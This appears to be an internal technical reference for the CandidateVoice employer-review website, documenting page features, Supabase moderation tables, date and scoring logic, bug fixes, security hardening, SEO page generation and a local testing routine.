- **Referral question (added July 2026):** "Did you have a referral or reference when applying?" — Skip/Yes/No select (`id="referral"`), full-width row at the bottom of the Application Details grid, maps to `had_referral`. Same question exists on the index.html modal (`sub-referral`) and the entry.html edit modal (`edit-referral`). See Section 10, note 20.
- Had a **critical bug (fixed June 2026):** duplicate `const SUPABASE_KEY` declaration in the same script block caused a silent SyntaxError that killed the entire script (no autocomplete, no submit). Fixed by removing the duplicate declaration.
- Honeypot field: `company_confirm`
- **Turnstile (December 2026):** `#turnstile-submit`, just above the error box and SUBMIT REVIEW. `submitReview()` refuses to post without a token, using the page's inline `.form-error` banner rather than an `alert()`, and resets the widget after every attempt.
- **Autocomplete escaping (Oct 2026):** the July XSS pass missed this page's `showDropdown()`, which put `employer_name` and `employer_website` raw into innerHTML, `data-*` attributes, and an inline `onclick`. It now uses the same `esc()`, `jsAttr()`, and escaped `highlightMatch()` as index.html, and the favicon domain uses `encodeURIComponent()`. Low real-world risk, since the names come only from approved reviews.
- **`?employer=` pre-fill (Oct 2026):** `submit.html?employer=Humana` fills the employer field. Once `loadEmployers()` resolves, a case-insensitive exact match is swapped for the canonical `employer_name` and its website is auto-filled through `selectEmployer()`, so link-driven submissions don't create duplicate spellings, which would break the exact-match company.html lookup. The swap is skipped if the visitor has already edited the field. The value is assigned via `.value` and never via innerHTML, and is capped at 200 characters. Use this for social replies, "who ghosted you?" comment threads, and partner links. company.html's zero-review state links here with the company name, as an "Applied here? Be the first to review" button.
- **Website field made optional, validation softened (July 2026):** the employer website field lost its `required` asterisk (has a hint instead) since requiring it was blocking submissions. Its favicon-based existence check (Google's favicon endpoint, not real verification) raised its timeout 4s→7s and now shows a neutral "couldn't preview this link" on failure instead of an alarming warning. Missing required fields and submission failures now surface as an inline `.form-error` banner with the offending field marked `.field-invalid`, replacing blocking `alert()` calls — form data stays intact either way. Same alert()→inline pattern should be followed for any future validation added here or in index.html's modal.

### entry.html
- Fetches single review by ID from `reviews` where `status = 'approved'`
- Displays score badge with hover tooltip showing score breakdown by field
- Upvote ("Me Too") button — calls the `increment_upvotes` RPC (since December 2026; it used to PATCH `upvotes` directly), uses localStorage to prevent double-voting. See Section 5, "Me Too via RPC".
- "Edit / Update" modal — submits to `submissions` with `update_notes: "Update to review ID {id}"` — goes through moderation before applying. **As of July 2026, the modal collects `when_ghosted`, `interview_invite`, and `interview_rounds`** (added after a user was ghosted post-interview and had no way to correct `interview_invite` through the normal edit flow — see Section 10, note 17). Fields sit directly under the Outcome dropdown: a When Were You Ghosted select, an Invited to Interview select, and an Interview Rounds number input, all defaulting to "No change" / empty so untouched fields stay null in the payload. **As of July 2026 the modal also collects `had_referral`** ("Referral or Reference?" — No change/Yes/No, `id="edit-referral"`, in the Application Details grid next to Resume Re-entry)
- Share button uses Web Share API with clipboard fallback
- Footer action row links: "🔗 Share", "✏️ Update this review", "💬 Discuss {Employer}" (added June 2026 — links to `company.html?name=...#comments`, jumping straight to the Discussion section — **renamed from "Company Notes" shortly after launch**), and "All {Employer} reviews →" (links to `company.html?name=...` with no fragment, landing at the top). The two company.html links are the same destination page but different scroll targets — Discuss goes to comments, All reviews goes to the top.

### company.html
- URL param: `?name=CompanyName`
- Fetches all approved reviews for that employer
- Calculates and displays: total reviews, ghosted rate %, hires reported, avg response time (days), avg experience score
- Ghosting streak badge: shows if 3+ most recent reviews (by date_applied) are all ghosted
- Position filter (client-side, no DB call)
- **Discussion section (added June 2026 as "Company Notes," renamed to "Discussion" shortly after launch — the `.section-title` text changed but the `id="comments"` anchor, CSS classes, and code comments still say "comments"/"comment", intentionally not renamed to avoid churn):** below the reviews list, `id="comments"` (the target of entry.html's `#comments` anchor, with `scroll-margin-top` so the sticky header doesn't overlap it). Reads approved rows from `company_comments` for this employer, renders them as `.comment-card`s, and offers a toggleable "+ Add a comment" form (10–1000 char limit, live char counter, honeypot field `comment_confirm`). Submits to `company_comments` with the anon key, `status: "pending"`, and `Prefer: return=minimal` (the `res.json()` parse is guarded so an empty 201 body doesn't throw a false failure — same fix as Section 10 note 16). Comments are moderated via the admin Comments tab before appearing. Since December 2026 the form also has a Turnstile widget (`#turnstile-comment`); `submitComment()` refuses to post without a token. This section is live on `company.html` only — it is intentionally NOT on the static `employers/{slug}.html` SEO pages (those only update on manual regenerate, so live-only avoids another staleness source).
  - **Anchor-scroll timing fix:** the `#comments` fragment in the "Discuss" link initially did not scroll into view. Cause: the browser performs its one-time scroll-to-anchor on initial page load, but `reviews-list` starts as a short "Loading reviews..." placeholder and only reaches full height once `loadCompany()`'s async fetch resolves and injects the review cards — which happens *after* the browser's anchor jump, pushing the Discussion section further down without correcting the scroll position. Fix: `loadCompany()` and `loadComments()` are now awaited together (`Promise.all`), and only after both resolve does the page check `window.location.hash === "#comments"` and call `document.getElementById("comments")?.scrollIntoView({ behavior: "smooth", block: "start" })` manually. Any future section added below dynamically-loaded content that needs to support a URL anchor should follow this same pattern — don't rely on the browser's native anchor jump when content above the target loads asynchronously.

### leaderboard.html
- Fetches all approved reviews in one call (limit 1000): `/rest/v1/reviews?select=*&status=eq.approved`
- Aggregates client-side into company objects
- Four tabs: Worst Offenders (lowest avg score, min 3 reviews), Most Reviewed, Best Experience (highest avg score, min 3 reviews), Ghosting Rate (highest %, min 2 reviews). The min-3 floor on Worst and Best is enforced in the `.filter()` as of July 2026 — before that it was documented but not actually in code (see Section 10, note 19). Ties on avg score break by review count descending on both boards. `scorePill()` always renders the numeric score (`Avg Experience: {n}/100 · {band}`), including at 0 — do not reintroduce the `pct > 0` guard that hid it.

### admin.html (LOCAL ONLY — NOT IN REPO)
- Password screen on load. The password is hardcoded in the file and only hides the UI; the real access boundary is that admin_server.py binds to this PC only and requires the per-launch token. That's one reason the file stays gitignored.
- Tabs: Pending, Approved, Rejected, **Comments** (added June 2026), Stats
- Pending tab reads from `submissions` where `status = 'pending'`
- Approved/Rejected tabs read from `reviews`
- **Comments tab** reads from `company_comments` where `status = 'pending'` (has its own pending-count badge, `comments-count`). `buildCommentCard()` renders each; `approveComment()` / `rejectComment()` PATCH `company_comments` status directly — no reviews-table branching, since comments aren't tied to a scored record. `loadComments()` runs as part of `loadAll()` on dashboard load.
- Approve button (submissions): reads submission, checks `update_notes` for edit flag, either PATCHes existing review or POSTs new review, then marks submission as approved
- Reject button: PATCHes submission `status = 'rejected'`
- Verify toggle: PATCHes `verified = true/false` on `reviews`
- Stats tab: pulls counts from both tables
- **All Supabase calls go through admin_server.py** (since 2026-12-07): `SUPABASE_URL` is `""`, so every call is a same-origin `/rest/v1/...`, and the fetch wrapper adds the launcher token. The page holds no anon or service key. The launcher's service key bypasses RLS entirely. The Clearbit website lookup still calls `autocomplete.clearbit.com` directly.
- **Missing-website lookup (July 2026):** since submit.html's website field is now optional (see above), pending reviews can arrive with no `employer_website`. Pending-tab cards missing it show a "⚠ No Website" badge with a lookup UI — queries Clearbit's autocomplete endpoint (`autocomplete.clearbit.com`, no key required) as-you-type, falls back to a Google search link if no match, and saves the picked/typed value straight to `submissions.employer_website` on select/blur.

---

## 8. Date Handling — Critical Notes

`date_applied` and `date_rejected` are stored as plain `date` type in PostgreSQL (no timezone). When JavaScript renders them with `new Date("2026-06-22")`, it interprets the string as UTC midnight, then converts to local time (CDT = UTC-5), rolling the date back by one day.

**The fix (applied June 2026 to admin.html):** Append `T00:00:00` before passing to `new Date()`:
```javascript
// WRONG — rolls back one day for CDT users:
new Date(r.date_rejected).toLocaleDateString(...)

// CORRECT:
new Date(r.date_rejected + 'T00:00:00').toLocaleDateString(...)
```

This fix has been applied to admin.html and company.html. Check for this pattern in any file that renders `date_applied` or `date_rejected`. The `created_at` field is a full timestamp with timezone and does NOT need this fix.

**Date arithmetic (e.g. response time in days) has an additional risk.** When both `date_applied` and `date_rejected` are passed to `new Date()` without `T00:00:00`, each date rolls back one day, causing the diff to be off by up to 2 days per record. For short turnarounds (1–2 days), this produces negative response times. Always apply the suffix to both dates and guard against negatives:

```javascript
// WRONG — can produce negative days for short turnarounds:
Math.round((new Date(r.date_rejected) - new Date(r.date_applied)) / 86400000)

// CORRECT — T00:00:00 on both, negative guard drops bad data:
const validDays = rtReviews
  .map(r => Math.round((new Date(r.date_rejected + 'T00:00:00') - new Date(r.date_applied + 'T00:00:00')) / 86400000))
  .filter(d => d >= 0);
```

This bug caused company.html to display -20 days avg response time for National Audubon Society. Fixed June 2026.

---

## 9. Scoring System

Scores are calculated by a **PostgreSQL trigger** (`set_experience_score` calling `calculate_experience_score`), not by JavaScript. The trigger fires on INSERT and UPDATE to `reviews`. To force a rescore, PATCH `updated_at` with a new timestamp.

Score factors (proportional — skipped fields excluded from both numerator and denominator):

| Factor | Points |
|---|---|
| Got job / Interviewing | 25 / 30 |
| Formal rejection ≤14 days | 20 / 30 |
| Ghosted | 0 / 30 |
| Salary disclosed | 15 / 15 |
| No cover letter | 10 / 10 |
| Cover letter optional | 6 / 10 |
| Cover letter required | 2 / 10 |
| No take-home assignment | 10 / 10 |
| No essay responses | 10 / 10 |
| No resume re-entry | 10 / 10 |

Bands: Poor < 25% · Fair 25–49% · Good 50–74% · Excellent 75%+

---

## 10. Known Quirks and Gotchas

1. **Never declare `const SUPABASE_KEY` twice in the same script block.** It causes a silent SyntaxError that kills the entire script. This burned us once already in submit.html.

2. **`submissions` and `reviews` are separate tables for a reason.** Do not merge them or redirect form submissions to `reviews` directly. The two-table architecture is the moderation system.

3. **The scoring trigger lives in Supabase, not in the frontend.** Don't add JavaScript score calculations — they'll conflict with the DB trigger. To trigger a rescore, touch `updated_at`.

4. **admin.html is never pushed to GitHub.** It contains the admin password. It runs locally only. Do not suggest deploying it or adding auth to GitHub Pages for it.

5. **Date fields need `T00:00:00` suffix** when passed to `new Date()` in JavaScript, or they roll back one day for US Central time users.

6. **Industry pills on index.html are dynamic** — pulled from the live `reviews` table. Don't hardcode them.

7. **The `update_notes` field on `submissions`** is the mechanism for the edit workflow. Format must be exactly `"Update to review ID {id}"` — the admin approval logic parses this string to determine whether to PATCH an existing review or INSERT a new one.

8. **Upvotes use localStorage** to prevent double-voting (key: `voted_{id}`). This is browser-local only — not server-enforced. Since December 2026 the server does guarantee each call adds exactly 1 (the `increment_upvotes` RPC), so a bad actor can inflate counts one click at a time but can no longer set an arbitrary number.

9. **cv_entry.html and cv_index.html no longer exist** (confirmed December 2026). Older versions of this document described them as possible legacy variants of entry.html and index.html.

10. **Supabase PATCH to `reviews` returns 200 even when blocked by RLS.** If an admin approve fires and shows success but the review doesn't update on the live site, check that the call went through admin_server.py (service key) and returned 2xx. The service role bypasses RLS entirely — no separate UPDATE policy on `reviews` is needed as of June 2026. If the service role key is correct and PATCHes still silently fail, check the RLS policies on `reviews`.

14. **admin.html holds no key (since 2026-12-07).** It used to carry an anon key and the service key in its source; both were removed when admin_server.py became a key-adding launcher (Section 2). If admin reads return 401, the service key in `.env` is wrong or missing; if they return 403, reload the page (the launcher restarted). If public submission or Me Too upvote breaks, check that the deployed files still use the publishable key. The service key must never appear in any deployed file or the repo.

11. **`submissions.status` column default must be `'pending'`**, set via SQL: `ALTER TABLE submissions ALTER COLUMN status SET DEFAULT 'pending'`. The Supabase UI save may not commit this reliably — always verify with `SELECT column_default FROM information_schema.columns WHERE table_name = 'submissions' AND column_name = 'status'`. If edit submissions arrive as `approved` and bypass the Pending queue entirely, this default is the first thing to check.

12. **The admin patch object in admin.html must use `!= null` checks, not truthiness checks.** The original code used `if (s.field_name)` which silently drops valid falsy values. The fixed version uses `if (s.field_name != null)`. Also, the patch object must include all editable fields: `ghosted_status`, `when_ghosted`, `interview_invite`, `interview_rounds`, `salary_disclosed`, `cover_letter_required`, `take_home_assignment`, `essay_responses`, `resume_reentry`, `review_general`, `review_best`, `review_worst`, `date_applied`, `date_rejected`, `employer_name`, `employer_website`, `position_applied`, `industry`.

13. **admin.html must be opened through admin_server.py, not as a file:// URL** (and not through `python -m http.server`, which has no key to add). Use `http://localhost:8766/admin.html`; `python admin_server.py --open` starts the launcher if the Startup shortcut hasn't.

15. **Employer names on index.html cards link to the employer SEO page, implemented June 2026 using a non-anchor span, NOT a nested `<a>`.** **⚠ UPDATED (later June 2026): the link target and the argument passed both changed — see the correction at the end of this note. The nested-anchor lesson below is still fully valid; only the destination and the slug-vs-name detail are superseded.** The whole card is already an anchor (`<a class="card" href="entry.html?id=...">`). The original attempt wrapped the employer name in its own `<a href="employers/...">`, which produced a nested anchor. Nested anchors are invalid HTML, so the browser parser auto-closed the outer card anchor at the inner one, the card content spilled out of its container, and the grid jumbled. That was the launch-day crash. The working fix does not use a second anchor at all: the name is a `<span class="card-employer card-employer-link" role="link" tabindex="0">` with an `onclick="goToEmployer(event, '${slug}')"` (and an Enter-key `onkeydown`). The `goToEmployer(e, slug)` helper calls `e.preventDefault()` and `e.stopPropagation()` before setting `window.location.href = "employers/" + slug + ".html"`, so clicking the name goes to the employer SEO page and clicking anywhere else on the card still opens `entry.html`. The slug is passed into the handler instead of the raw name, which keeps the inline attribute quote-safe even for names with apostrophes (Macy's, L'Oréal). **The `slugify()` function in index.html must stay byte-for-byte identical to the one in `generate-employer-pages.js`** or the links will point at filenames that do not exist. Do NOT go back to wrapping the name in an `<a>`.

    **⚠ CORRECTION (later June 2026):** The card employer link no longer points at `employers/{slug}.html`. `goToEmployer` now navigates to `company.html?name=` + the URL-encoded raw employer name, so a card click lands one hop away on the live company page (reviews + Discussion comments) instead of the static SEO snapshot. The handler signature changed from `goToEmployer(e, slug)` to `goToEmployer(e, name)`, and the name is now passed via a `data-employer` attribute read at click time (`this.dataset.employer`) rather than interpolated into the inline `onclick` — this is more robust than the old slug approach for apostrophes/quotes (Macy's, L'Oréal). `slugify()` is no longer called inside `buildCard`, but it remains defined in index.html and MUST still stay byte-for-byte in sync with `generate-employer-pages.js`, which uses it to name the static files. The nested-anchor prohibition above is unchanged and still critical: `goToEmployer` still navigates via `window.location.href` with `preventDefault()` + `stopPropagation()`, so the card's outer anchor is never nested. The static SEO pages still exist and still link onward to `company.html`; only the internal card link was repointed. Minor SEO tradeoff accepted: internal card links no longer pass link signal to the SEO pages, but those pages rank via the sitemap/Search Console path, which is primary.

16. **`Prefer: return=representation` on a `submissions` INSERT fails for anon with error 42501, even though the INSERT policy allows the row.** entry.html's edit/update flow (`submitEdit()`) POSTs to `submissions` with the anon key. It originally sent `Prefer: return=representation`, which tells PostgREST to read the just-inserted row back and return it in the response body. `submissions` has no anon SELECT policy (SELECT is restricted to `authenticated` so the moderation queue stays private, see Section 5), so the read-back half of the request is blocked by RLS and the whole statement fails. The response is a misleading `401 Unauthorized` carrying `proxy-status: PostgREST; error=42501` and the body `"new row violates row-level security policy for table submissions"`. That message reads like the INSERT policy rejected the row, but the INSERT policy is fine (permissive, `with_check = true`, anon allowed, confirmed in the Section 5 snapshot). What actually failed is the SELECT evaluated for the representation read-back. New submissions from submit.html and the index.html modal were never affected because both already use `Prefer: return=minimal` and never read the row back. **Fix (June 2026):** entry.html `submitEdit()` now sends `Prefer: return=minimal`, and the `const data = await res.json()` parse was moved inside the `if (!res.ok)` branch. This second change is mandatory, not cosmetic: with `return=minimal` a successful insert returns a `201` with an empty body, so an unconditional `res.json()` throws on the empty string, the `catch` block fires, and the user sees a false "Submission failed" even though the row landed. **Do NOT fix this by adding an anon SELECT policy on `submissions`.** That would expose the entire pending moderation queue to the public, the exact opposite of the private-queue design. The rule going forward: any anon write path to `submissions` uses `return=minimal`. Diagnosing this took a full session because the 401 status code and the `WWW-Authenticate: Bearer` header point at authentication, while the real signal was the PostgREST `error=42501` code (Postgres `insufficient_privilege`, the RLS denial code) buried in the `proxy-status` header. When a Supabase write returns 401, read the `proxy-status` header and response body before assuming a key problem.

17. **The edit modal's field list was never audited against the admin patch list, and it drifted.** admin.html's `approveSubmission()` patch object (note 12, above) has always included `when_ghosted`, `interview_invite`, and `interview_rounds` as approvable fields, but entry.html's edit modal never rendered inputs for them. A user who was ghosted after interviewing had no way to correct their `interview_invite` value through the normal edit flow and had to hand-edit the row directly in Supabase, bypassing moderation entirely. **Fix (July 2026):** added a When Were You Ghosted select, an Invited to Interview select, and an Interview Rounds number input to the edit modal, and wired all three into the `submitEdit()` payload. `interview_rounds` deliberately does not use the `value || null` pattern used elsewhere in the payload, because `0 || null` evaluates to `null` and would silently drop a legitimate "0 rounds" answer; it uses an explicit `!== ""` check with `parseInt` instead. The matching display fix in admin.html (note 18) has the same 0-rounds pitfall and is handled the same way. **The lesson going forward: any time a new field is added to the `reviews` schema and the admin patch object, check the entry.html edit modal in the same session** — the two are supposed to stay in sync but nothing enforces it, and the admin side being "ready" for a field gives no signal that the public side actually collects it.

18. **`buildSubmissionCard()` in admin.html only surfaced five of the fields the patch object could apply, so admins were approving edits blind to fields the modal didn't yet expose.** Added `Interviewed` and `Rounds` tags to the pending-submission card display (July 2026, alongside note 17). `Interviewed` reuses the existing `fieldTag()` helper, but `Rounds` does not, since `fieldTag()` treats any falsy value (including `0`) as absent and would hide a real "0 rounds" answer. `Rounds` uses an inline `s.interview_rounds != null` check instead. Same 0-vs-null lesson as note 17, now on both the collection side and the display side.

19. **The leaderboard's "min 3 reviews" rule for Worst Offenders and Best Experience was documented but never actually enforced in code, and the score display hid the very number it ranks by.** Three related leaderboard.html fixes landed together (July 2026):
    - **Missing minimum (the drift):** Section 7 and this doc long claimed Worst and Best required 3+ reviews, but the `switch` in the render function only filtered on `c.avgScore != null` with no count floor. A single 100%-ghosted review could take gold. A user flagged CarGurus (1 review) ranked #1 Worst Offender. Fixed by adding `&& c.count >= 3` to both the `worst` and `best` filters. Ghosting Rate already correctly enforced `count >= 2` and was left alone. The lesson: this doc is not self-enforcing — a documented threshold means nothing until you confirm the filter is actually in the code. When the ranking looks wrong, read the actual `.filter()` before trusting the spec.
    - **Score-at-0 suppression (the confusing symptom):** `scorePill()` used `pct > 0 ? "... · {pct}%" : "Avg Experience: {band}"`, so when a company's average score rounded to 0 (common for all-ghosted employers), the number was hidden and the pill showed only "Avg Experience: Poor." Every worst-offender row then looked identical, making the sort order appear arbitrary even though the underlying scores differed. This is why two "100% ghosted" companies could legitimately rank differently (ghosting only zeroes the 30-point outcome factor; the process factors — salary, cover letter, take-home, essays, resume re-entry — still vary), but the board gave no visible reason. Fixed by always rendering the number: `Avg Experience: {pct}/100 · {band}`.
    - **Count tiebreaker (the enhancement):** when average scores are equal, both Worst and Best now break the tie by review count descending (`.sort((a, b) => a.avgScore - b.avgScore || b.count - a.count)` on worst, `b.avgScore - a.avgScore || b.count - a.count` on best). More corroborating reviews ranks higher on both boards. This is a tiebreaker only, NOT confidence weighting — it moves rows only when scores are equal to the decimal. If near-but-not-equal scores (0.0 vs 0.4) still produce an ordering that feels wrong, that is the signal to consider a confidence-weighted ranking (IMDb-style), which was discussed and deliberately deferred as a larger change that would reorder the whole board.
    - Tab subtitle labels (`tabLabels`) for worst and best were updated to read "(3 reviews minimum)" so the rule is visible to users, matching how the ghosted tab already discloses "(min. 2 reviews)."

20. **`had_referral` field (added July 2026).** "Did you have a referral or reference when applying?" — yes/no, nullable, on both `submissions` and `reviews` (added via `add_referral_column.sql`: `ALTER TABLE ... ADD COLUMN IF NOT EXISTS had_referral text` on each). Collected in three places: submit.html (`id="referral"`, Skip/Yes/No), the index.html submit modal (`id="sub-referral"`, Skip/Yes/No), and the entry.html edit modal (`id="edit-referral"`, No change/Yes/No). admin.html shows it as a field tag on submission cards, lists it in the edit-request "Changes submitted" summary, includes it in the approve-edit PATCH, and copies it into the new-review INSERT on approval — all four spots must stay in sync when adding any future field, or the value silently drops at moderation. The field is NOT part of the scoring trigger and is not yet displayed on entry.html, company.html, or the SEO pages — it is collected and stored only. Remember the SQL must run in Supabase BEFORE the frontend deploys, or inserts fail with an unknown-column error.

21. **Doubled-protocol website values (`https://https://...`) — root cause found and fixed (July 2026).** The website field on both submission forms pre-fills `https://` on focus (added earlier because bare domains broke downstream functionality). Users pasting a full URL landed it after the pre-fill, producing `https://https://example.com` — and every cleanup path only checked `startsWith("https://")`, which the doubled value passes, so nothing caught it. Fix: both forms (submit.html website field, index.html modal `sub-website` field) now collapse repeated protocols with `val.replace(/^(https?:\/\/)+(?=https?:\/\/)/i, "")` at three points — live on `input` (so pastes visibly self-correct), on `blur`, and again inside `submitReview()` as the safety net. Handles triple-stacking and mixed `https://http://`. Existing bad rows in `reviews` and `submissions` (5 at the time) were cleaned with a one-off `regexp_replace` UPDATE in the Supabase SQL Editor (`WHERE employer_website ~* '^(https?://){2,}'`). If a doubled value ever reappears, check that all three dedupe points survived in both files. This closes the "watch for double-scheme website values" maintenance item in Section 16.

22. **Zero submissions despite growing social-driven traffic — diagnosed via Microsoft Clarity (July 2026).** Joe was running ads and engaging in comments to drive visits, traffic was up, but submissions stayed at zero. Checked the Clarity dashboard (project `xr6km3ywvh`, see Section 2): 73 sessions / 3 days, 89% via Facebook or Instagram's in-app browser, 1.26 pages/session, 86% avg scroll depth — and critically, **only 1 of 73 sessions ever reached `submit.html`**. That ratio was the tell: this wasn't people reaching the form and abandoning it, it was people never finding the form at all. Cross-referencing against the actual HTML confirmed why: the only "Share Your Experience" link lived inside `.header-nav`, hidden (`display: none`) at the same ≤640px breakpoint that 89% of visitors were on, with no fallback CTA anywhere else on the page. Fix described in Section 7/Section 12 (hero button + sticky bottom bar). **The general lesson: if a conversion funnel looks broken, check Clarity's top-pages list before assuming the form itself is the problem** — a page nobody ever lands on will always show zero conversions, and that's indistinguishable from a broken form unless you check which step of the funnel traffic is actually reaching. Also worth setting up an actual Clarity funnel (homepage → submit.html → form-submitted) instead of inferring drop-off from raw page-view counts — not yet done, listed in Section 16.

23. **CSP blocked Meta Pixel's long-event fallback; charset was past the 1024-byte window (Oct 2026).** Meta's `fbevents.js` sends each event as an image GET if the URL is under 2048 chars (32KB in FB/IG in-app browsers). Over that limit, non-Chrome browsers use `sendBeacon`, which `connect-src` already allowed, and Chrome falls back to a hidden form POST into a hidden iframe on `www.facebook.com`. `form-action 'self'` and the missing `frame-src` blocked that fallback, so long events from Chrome were silently dropped. Normal PageView and click events were unaffected. Fixed on all 8 CSP pages: `form-action 'self' https://www.facebook.com;` plus `frame-src https://www.facebook.com;`. Because img-src and connect-src already allow that host, this adds no new exfiltration destination. In the same pass, `<meta charset>` moved to the first line of `<head>` on all 8 pages. The CSP comment and meta tag had pushed it 1.3–2.4KB in, which caused the garbled "â€"" in titles during local testing (production was masked by GitHub Pages' charset header). **Rule: anything added at the top of `<head>` goes below `<meta charset>`.** The CSP block is identical across the 8 pages, so edit it in all of them together. **One exception since December 2026:** index.html, submit.html and company.html also allow `https://challenges.cloudflare.com` in `script-src` and `frame-src` for Turnstile. Keep that addition on those three when syncing the block.

25. **The 1,000-row cap (fixed December 2026, before it bit).** PostgREST returns at most 1,000 rows per request. The employer autocomplete (index.html, submit.html), the industry pill counts (index.html) and the leaderboard each read reviews in one request; the leaderboard even asked for `limit=1000` explicitly. Past 1,000 approved reviews (604 at the time), employers would have silently vanished from search and the rankings would have ignored older reviews. Each of those pages now has a `fetchAllRows()` helper that pages through `limit=1000&offset=N` (ordered by id) until a short page. `generate-employer-pages.js` already paged. Any new query that reads all reviews must use the helper.

24. **Security pass (December 2026).** Turnstile on the index.html modal and company.html comment form (Section 2); Me Too moved to the `increment_upvotes` RPC (Section 5), and anon's direct UPDATE on `reviews` was revoked the same day; copyright updated to 2026 on every page and in `generate-employer-pages.js` (the employer pages pick it up on the next regenerate). Every repo on the PC now has secret-guard `pre-commit`/`pre-push` hooks that refuse commits and pushes containing keys, and Claude Code is blocked from bypassing them. A full-history scan of this repo came back clean.

26. **`heard_about` field (December 2026).** Optional "How did you hear about CandidateVoice?" free-text box (`maxlength="100"`; it started as a dropdown and was switched to typed answers the same day, so people can name the exact post, group or person), just above the email field on submit.html (`id="heard-about"`) and the index.html modal (`id="sub-heard-about"`). Not on the entry.html edit modal, because an update comes from someone who already found the site. Added because new reviews arrived while no social posting was happening, and the referrer in analytics can't be tied to a submission (in-app browsers often strip it). Unlike `had_referral`, it lives on `submissions` only and is **not** copied to `reviews`: it describes the submitter, not the employer, and `reviews` is publicly readable. So admin.html only needs it as a "Heard via" field tag; the approve INSERT and edit PATCH lists stay unchanged. `add_heard_about_column.sql` adds the column and redefines `submit_review` with it in the explicit column list (trimmed and capped at 100 chars server-side). **Any future submission field must be added to that RPC's column list too**, or it is silently dropped, since the function inserts only the columns it names. Unlike the old direct-insert days, the pages can deploy before the SQL runs: `jsonb_populate_record` ignores keys that aren't columns. To read them: `select created_at::date, employer_name, heard_about from submissions where heard_about is not null order by created_at desc limit 50;`

---

## 11. Employer SEO Pages

Static per-employer HTML pages are generated by `generate-employer-pages.js` and live in the `/employers/` directory. These pages are committed to the repo and deployed via GitHub Pages.

**Script location:** `generate-employer-pages.js` (repo root)
**Output directory:** `/employers/` (committed to repo)
**Run command:**
```bash
node generate-employer-pages.js
```

**What the script does:**
1. Queries Supabase for all approved reviews (paginated, handles 1,000+ records)
2. Groups reviews by employer and aggregates stats (avg score, ghosting rate, avg response days, hires reported, ghosting streak)
3. Writes a static HTML file to `/employers/{slug}.html` for each employer
4. Writes `/employers/sitemap.xml` listing every employer page

**Slugify logic:** employer names are lowercased, non-alphanumeric characters replaced with hyphens, leading/trailing hyphens stripped. Example: "Brown-Forman Corporation" → `brown-forman-corporation`.

**Each employer page includes:**
- Employer name, favicon (Google Favicon API), review count
- Ghosting streak badge (shown if 3+ most recent reviews are all ghosted)
- Stats grid: ghosting rate %, avg experience score with band badge, avg response time in days, hires reported, total reviews
- CTA linking to `company.html?name=` for full review list and to `submit.html`
- Canonical URL and Open Graph meta tags for SEO

**Sitemap:** `/employers/sitemap.xml` lists every employer page plus `index.html` and `leaderboard.html`. Submit this sitemap to Google Search Console at `https://search.google.com/search-console` after each regeneration.

**Maintenance frequency:** Regenerate whenever new employers are added (i.e., after a batch of reviews is approved). Add to the post-approval checklist.

**After running:**
```bash
git add employers/
git commit -m "Regenerate employer SEO pages"
git push
```

**Node version note:** Script uses native `fetch` (Node 18+). If running an older Node version, install `node-fetch` and require it at the top of the script.

---

## 12. Design System

- **Primary blue:** `#1a4fa0`
- **Dark navy:** `#0d2d6b`
- **Accent orange:** `#f5a623`
- **Background:** `#f5f6fa`
- **Cards:** white with `#e8eaf0` border, `border-radius: 12–16px`
- **Font:** Inter (Google Fonts), weights 400/500/600/700
- **Nav links:** pill-shaped, `border-radius: 20px`
- **Primary CTA buttons:** orange (`#f5a623`)
- **Mobile breakpoint:** 640px — hamburger menu replaces nav
- **Hero CTA button (`.btn-hero-cta`, added July 2026):** solid orange (`#f5a623`) button in the hero, below the tagline, above the stats row. Same brand orange as `.nav-link.primary`, just a bigger tap target for a section that's visible without scrolling on any breakpoint.
- **Sticky mobile CTA bar (`.sticky-cta-bar`, added July 2026):** `display: none` by default; at ≤640px becomes `position: fixed; bottom: 0`, white background, `#e8eaf0` top border, soft upward box-shadow, containing one full-width orange button. Exists specifically because the hamburger-gated nav CTA was going undiscovered on mobile — see Section 10, note 22.

Score badge colors:
- Poor: `#fee2e2` / `#dc2626` (red)
- Fair: `#fef3c7` / `#d97706` (yellow)
- Good: `#d1fae5` / `#059669` (green)
- Excellent: `#fff7e6` / `#f5a623` (orange/gold)

---

## 13. Local Testing Protocol — REQUIRED Before Every Push

**Never push a change directly to GitHub without testing it locally first.** This applies to every file change on every page, no exceptions.

**Steps:**

1. Make your edit to the file
2. Open Git Bash, navigate to the repo root (`cd ~/Candidate_Voice`)
3. Start the local server:
   ```bash
   python -m http.server 8080 --bind 127.0.0.1
   ```
4. Open your browser to `http://localhost:8080/[changed-file].html`
5. Verify the change looks correct at full desktop width
6. Resize the browser window narrow (below 640px) to check mobile layout
7. Open browser console (F12 → Console tab) and confirm no red errors
8. Only after all checks pass: `git add`, `git commit`, `git push`

**Stop the local server** when done: Ctrl+C in Git Bash.

This process costs 2 minutes and prevents broken deploys to the live site. Skipping it cost a broken card layout on launch day.

**Known limitations of local testing:**

- The card grid on index.html requires live Supabase data to render correctly. Local testing will show no cards or a broken layout even when the code is fine. This is a false positive — layout verification for index.html must be done on the live site immediately after pushing.
- The browser console (F12) is still worth checking locally for JavaScript errors even if the visual layout looks wrong.

**If you edited a file locally but have NOT pushed it yet and want to discard the changes:**

```bash
git checkout -- index.html
```

Replace `index.html` with whichever file you want to restore. This throws away all local unpushed changes to that file and restores it to exactly what is on GitHub. Run this any time you have a modified file sitting in your local folder that you do not want to push.

---

## 14. Keeping This Document Current

This document is only useful if it reflects what actually happened. After any session where something significant is built, broken, fixed, or decided, update this file and commit it.

**Triggers for updating this document:**
- A new feature or script is added
- A bug is found and fixed (add it to Section 10)
- A known-bad approach is attempted and reverted (add a do-not-revisit note to Section 10)
- An architectural decision is made (RLS changes, schema changes, new tables)
- A new file is added to the repo

**One-off SQL fixes are NOT repo files.** For ad-hoc Supabase data corrections (like the doubled-protocol cleanup), show the SQL in the chat window for Joe to copy/paste into the SQL Editor — do not save it as a .sql file in the repo. Repo .sql files are reserved for schema changes that future sessions need (e.g., `add_referral_column.sql`). Document the fix itself in Section 10 instead.

**Commit it like any other file:**
```bash
git add CandidateVoice_Technical_Reference.md
git commit -m "Update technical reference"
git push
```

The version on GitHub is the source of truth. If your local copy and the repo diverge, the repo wins.

**Before pushing any update to the live site**, always follow the local testing protocol in Section 13. No exceptions — this includes documentation-only pushes that touch HTML files.

---

## 15. Checklist Before Making Changes

Before editing any file, confirm:

- [ ] **Local test completed** — ran `python -m http.server 8080 --bind 127.0.0.1`, verified visually at desktop and mobile width, no console errors
- [ ] Which table does this feature read from / write to? (`reviews` = public approved, `submissions` = pending moderation queue)
